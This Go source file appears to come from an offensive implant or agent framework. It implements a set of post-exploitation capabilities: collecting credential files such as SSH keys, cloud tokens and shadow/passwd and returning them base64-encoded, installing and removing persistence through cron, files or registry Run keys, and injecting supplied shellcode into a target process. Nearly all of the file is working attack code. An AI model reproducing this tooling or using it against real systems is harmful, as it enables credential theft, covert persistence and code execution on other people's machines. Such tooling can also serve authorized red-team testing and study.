package main

import (
	"context"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"os"
	"strings"
	"time"
)

const (
	m8CredCollectDefaultMax = 65536
	m8CredCollectMaxBytes   = 524288
	m8InjectMaxShellcode    = 1 << 20
)

func credKind(path string) string {
	lower := strings.ToLower(path)
	switch {
	case strings.Contains(lower, "id_rsa") || strings.Contains(lower, "id_ed25519") ||
		strings.Contains(lower, "id_ecdsa") || strings.Contains(lower, ".ssh") ||
		strings.HasSuffix(lower, ".pem") || strings.HasSuffix(lower, ".key"):
		return "ssh_key"
	case strings.Contains(lower, "aws") || strings.Contains(lower, "azure") ||
		strings.Contains(lower, "gcloud") || strings.Contains(lower, "git-credentials") ||
		strings.Contains(lower, "netrc") || strings.Contains(lower, "credentials"):
		return "cloud_token"
	case strings.Contains(lower, "shadow") || strings.Contains(lower, "passwd"):
		return "password"
	default:
		return "secret_file"
	}
}

func looksLikeRegistryPath(path string) bool {
	u := strings.ToUpper(strings.TrimSpace(path))
	return strings.HasPrefix(u, `HKLM\`) || strings.HasPrefix(u, `HKCU\`) ||
		strings.HasPrefix(u, `HKEY_LOCAL_MACHINE\`) || strings.HasPrefix(u, `HKEY_CURRENT_USER\`)
}

func runTokenEnum(ctx context.Context) (capabilityResult, error) {
	if err := ctx.Err(); err != nil {
		return capabilityResult{}, err
	}
	return tokenEnumPlatform(ctx)
}

func runCredCollect(ctx context.Context, params map[string]json.RawMessage) (capabilityResult, error) {
	path, err := stringParam(params, "path", "")
	if err != nil {
		return capabilityResult{}, err
	}
	path = strings.TrimSpace(path)
	if path == "" {
		return capabilityResult{}, fmt.Errorf("%w: path required", errInvalidParams)
	}
	maxBytes, err := int64Param(params, "max_bytes", m8CredCollectDefaultMax)
	if err != nil {
		return capabilityResult{}, err
	}
	if maxBytes < 1 {
		maxBytes = m8CredCollectDefaultMax
	}
	if maxBytes > m8CredCollectMaxBytes {
		maxBytes = m8CredCollectMaxBytes
	}
	if err := ctx.Err(); err != nil {
		return capabilityResult{}, err
	}
	f, err := os.Open(path)
	if err != nil {
		return capabilityResult{}, err
	}
	defer f.Close()
	st, err := f.Stat()
	if err != nil {
		return capabilityResult{}, err
	}
	if !st.Mode().IsRegular() {
		return capabilityResult{}, fmt.Errorf("%w: cred_collect requires a regular file", errInvalidParams)
	}
	data, err := io.ReadAll(io.LimitReader(f, maxBytes+1))
	if err != nil {
		return capabilityResult{}, err
	}
	if err := ctx.Err(); err != nil {
		return capabilityResult{}, err
	}
	truncated := false
	if int64(len(data)) > maxBytes {
		data = data[:maxBytes]
		truncated = true
	}
	sum := sha256.Sum256(data)
	return bytesPayloadResult("cred_collect", map[string]any{
		"supported":       true,
		"path":            path,
		"kind":            credKind(path),
		"file_size":       st.Size(),
		"collected_bytes": len(data),
		"truncated":       truncated,
		"sha256":          hex.EncodeToString(sum[:]),
		"encoding":        "base64",
		"content_base64":  base64.StdEncoding.EncodeToString(data),
	})
}

func runPersistInstall(ctx context.Context, params map[string]json.RawMessage) (capabilityResult, error) {
	mechanism, err := stringParam(params, "mechanism", "")
	if err != nil {
		return capabilityResult{}, err
	}
	name, err := stringParam(params, "name", "")
	if err != nil {
		return capabilityResult{}, err
	}
	path, err := stringParam(params, "path", "")
	if err != nil {
		return capabilityResult{}, err
	}
	command, err := stringParam(params, "command", "")
	if err != nil {
		return capabilityResult{}, err
	}
	mechanism = strings.ToLower(strings.TrimSpace(mechanism))
	name = strings.TrimSpace(name)
	path = strings.TrimSpace(path)
	if name == "" || path == "" || strings.TrimSpace(command) == "" {
		return capabilityResult{}, fmt.Errorf("%w: mechanism, name, path and command are required", errInvalidParams)
	}
	sum := sha256.Sum256([]byte(command))
	out := map[string]any{
		"supported":  true,
		"mechanism":  mechanism,
		"name":       name,
		"path":       path,
		"size_bytes": len(command),
		"sha256":     hex.EncodeToString(sum[:]),
		"installed":  true,
	}
	switch mechanism {
	case "file", "cron":
		content := command
		if !strings.HasSuffix(content, "\n") {
			content += "\n"
		}
		if mechanism == "cron" {
			content = "# cyberstrike-managed: " + name + "\n" + content
		}
		if err := ctx.Err(); err != nil {
			return capabilityResult{}, err
		}
		if err := os.WriteFile(path, []byte(content), 0o600); err != nil {
			return capabilityResult{}, err
		}
		if err := ctx.Err(); err != nil {
			return capabilityResult{}, err
		}
	case "run_key":
		fields, err := persistRegistrySet(ctx, name, path, command)
		if err != nil {
			return capabilityResult{}, err
		}
		for k, v := range fields {
			out[k] = v
		}
	default:
		return capabilityResult{}, fmt.Errorf("%w: unsupported persistence mechanism %q", errInvalidParams, mechanism)
	}
	return bytesPayloadResult("persist_install", out)
}

func runPersistRemove(ctx context.Context, params map[string]json.RawMessage) (capabilityResult, error) {
	name, err := stringParam(params, "name", "")
	if err != nil {
		return capabilityResult{}, err
	}
	path, err := stringParam(params, "path", "")
	if err != nil {
		return capabilityResult{}, err
	}
	name = strings.TrimSpace(name)
	path = strings.TrimSpace(path)
	if name == "" || path == "" {
		return capabilityResult{}, fmt.Errorf("%w: name and path are required", errInvalidParams)
	}
	if err := ctx.Err(); err != nil {
		return capabilityResult{}, err
	}
	if looksLikeRegistryPath(path) {
		fields, err := persistRegistryDelete(ctx, name, path)
		if err != nil {
			return capabilityResult{}, err
		}
		out := map[string]any{
			"supported": true, "mechanism": "run_key", "name": name, "path": path,
		}
		for k, v := range fields {
			out[k] = v
		}
		return bytesPayloadResult("persist_remove", out)
	}
	existed := true
	removed := true
	if err := os.Remove(path); err != nil {
		if errors.Is(err, os.ErrNotExist) {
			existed = false
			removed = false
		} else {
			return capabilityResult{}, err
		}
	}
	if err := ctx.Err(); err != nil {
		return capabilityResult{}, err
	}
	return bytesPayloadResult("persist_remove", map[string]any{
		"supported": true, "mechanism": "file", "name": name, "path": path,
		"existed": existed, "removed": removed,
	})
}

func runInject(ctx context.Context, params map[string]json.RawMessage) (capabilityResult, error) {
	pid, err := int64Param(params, "pid", 0)
	if err != nil {
		return capabilityResult{}, err
	}
	if pid < 1 || pid > 0x7fffffff {
		return capabilityResult{}, fmt.Errorf("%w: pid must be a positive 32-bit integer", errInvalidParams)
	}
	shellcodeB64, err := stringParam(params, "shellcode_base64", "")
	if err != nil {
		return capabilityResult{}, err
	}
	filePath, err := stringParam(params, "path", "")
	if err != nil {
		return capabilityResult{}, err
	}
	timeoutMs, err := int64Param(params, "timeout_ms", 2000)
	if err != nil {
		return capabilityResult{}, err
	}
	if timeoutMs < 100 || timeoutMs > 60000 {
		return capabilityResult{}, fmt.Errorf("%w: timeout_ms must be in [100,60000]", errInvalidParams)
	}
	var shellcode []byte
	if strings.TrimSpace(shellcodeB64) != "" {
		shellcode, err = base64.StdEncoding.DecodeString(strings.TrimSpace(shellcodeB64))
		if err != nil {
			return capabilityResult{}, fmt.Errorf("%w: shellcode_base64 is not valid base64", errInvalidParams)
		}
	} else {
		filePath = strings.TrimSpace(filePath)
		if filePath == "" {
			return capabilityResult{}, fmt.Errorf("%w: shellcode_base64 or path required", errInvalidParams)
		}
		st, err := os.Stat(filePath)
		if err != nil {
			return capabilityResult{}, err
		}
		if !st.Mode().IsRegular() {
			return capabilityResult{}, fmt.Errorf("%w: shellcode path must be a regular file", errInvalidParams)
		}
		if st.Size() <= 0 || st.Size() > m8InjectMaxShellcode {
			return capabilityResult{}, fmt.Errorf("%w: shellcode must be 1..1048576 bytes", errInvalidParams)
		}
		shellcode, err = os.ReadFile(filePath)
		if err != nil {
			return capabilityResult{}, err
		}
	}
	if len(shellcode) == 0 || len(shellcode) > m8InjectMaxShellcode {
		return capabilityResult{}, fmt.Errorf("%w: shellcode must be 1..1048576 bytes", errInvalidParams)
	}
	if err := ctx.Err(); err != nil {
		return capabilityResult{}, err
	}
	return injectPlatform(ctx, uint32(pid), shellcode, time.Duration(timeoutMs)*time.Millisecond)
}
